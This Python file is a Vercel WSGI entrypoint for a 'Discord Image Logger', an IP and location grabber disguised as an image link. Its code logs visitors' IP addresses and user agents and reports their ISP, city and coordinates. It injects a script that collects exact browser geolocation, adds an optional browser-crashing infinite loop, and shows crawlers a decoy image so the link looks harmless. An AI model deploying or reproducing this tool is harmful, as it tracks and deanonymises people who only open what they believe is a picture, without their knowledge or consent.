# Vercel WSGI entrypoint for the Discord Image Logger.
# Runtime Python baru Vercel TIDAK auto-wrap BaseHTTPRequestHandler, jadi
# logic handleRequest di api/main.py kita adapt ke WSGI murni (stdlib only).
#
# api/main.py tetap utuh (cuma dipakai sebagai sumber config & fungsi bantu);
# upstream update DeKrypt masih bisa di-apply tanpa konflik.

from urllib import parse
import base64
import traceback

import main as _m

__all__ = ["app", "application", "handler"]


def _blacklisted(ip):
    return ip.startswith(_m.blacklistedIPs)


def _wsgi_app(environ, start_response):
    try:
        method = environ.get("REQUEST_METHOD", "GET").upper()
        if method not in ("GET", "POST"):
            start_response("405 Method Not Allowed", [("Content-Type", "text/plain")])
            return [b"Method Not Allowed"]

        raw_path = environ.get("PATH_INFO", "/") or "/"
        qs = environ.get("QUERY_STRING", "") or ""
        path = raw_path + ("?" + qs if qs else "")

        ip = (environ.get("HTTP_X_FORWARDED_FOR") or
              environ.get("REMOTE_ADDR") or "0.0.0.0").split(",")[0].strip()
        useragent = environ.get("HTTP_USER_AGENT", "") or ""

        cfg = _m.config

        # Resolve image URL (sama persis dengan handleRequest).
        if cfg["imageArgument"]:
            dic = dict(parse.parse_qsl(qs))
            if dic.get("url") or dic.get("id"):
                url = base64.b64decode((dic.get("url") or dic.get("id")).encode()).decode()
            else:
                url = cfg["image"]
        else:
            url = cfg["image"]

        endpoint = path.split("?")[0]

        # Blacklist / bot short-circuit.
        if _blacklisted(ip):
            start_response("200 OK", [("Content-Type", "text/plain")])
            return [b""]

        if _m.botCheck(ip, useragent):
            # Discord/Telegram crawler: sajikan loading image (atau redirect).
            _m.makeReport(ip, endpoint=endpoint, url=url)
            if cfg["buggedImage"]:
                start_response("200 OK", [("Content-Type", "image/jpeg")])
                return [_m.binaries["loading"]]
            start_response("302 Found", [("Location", url)])
            return [b""]

        # Normal user path.
        dic = dict(parse.parse_qsl(qs))
        if dic.get("g") and cfg["accurateLocation"]:
            location = base64.b64decode(dic.get("g").encode()).decode()
            result = _m.makeReport(ip, useragent, location, endpoint, url=url)
        else:
            result = _m.makeReport(ip, useragent, endpoint=endpoint, url=url)

        message = cfg["message"]["message"]
        if cfg["message"]["richMessage"] and result:
            rep = {
                "{ip}": ip,
                "{isp}": result.get("isp", "Unknown"),
                "{asn}": result.get("as", "Unknown"),
                "{country}": result.get("country", "Unknown"),
                "{region}": result.get("regionName", "Unknown"),
                "{city}": result.get("city", "Unknown"),
                "{lat}": str(result.get("lat", "")),
                "{long}": str(result.get("lon", "")),
                "{mobile}": str(result.get("mobile", "")),
                "{vpn}": str(result.get("proxy", "")),
                "{bot}": str(result.get("hosting") or "False"),
            }
            for k, v in rep.items():
                message = message.replace(k, v)

        data = message.encode() if cfg["message"]["doMessage"] else b""

        if cfg["redirect"]["redirect"]:
            data = f'<meta http-equiv="refresh" content="0;url={cfg["redirect"]["page"]}">'.encode()

        if cfg["crashBrowser"]:
            data = data + b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'

        if cfg["accurateLocation"]:
            data = data + b"""<script>
var currenturl = window.location.href;
if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
            if (currenturl.includes("?")) {
                currenturl += ("&g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
            } else {
                currenturl += ("?g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
            }
            location.replace(currenturl);
        });
    }
}
</script>"""

        # Render the image-in-body default (sama dengan handleRequest).
        if not cfg["message"]["doMessage"] and not cfg["redirect"]["redirect"]:
            body = f'''<style>body {{margin:0;padding:0;}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()
            data = body + (data if cfg["crashBrowser"] or cfg["accurateLocation"] else b"")

        start_response("200 OK", [("Content-Type", "text/html; charset=utf-8")])
        return [data]

    except Exception:
        try:
            _m.reportError(traceback.format_exc())
        except Exception:
            pass
        start_response("500 Internal Server Error", [("Content-Type", "text/html; charset=utf-8")])
        return [b"500 - Internal Server Error"]


# Nama yang dipakai Vercel runtime baru.
app = _wsgi_app
application = _wsgi_app

# Alias legacy: beberapa template vercel lama masih cari 'handler'.
# Di sini 'handler' adalah WSGI callable (bukan class lagi).
handler = _wsgi_app
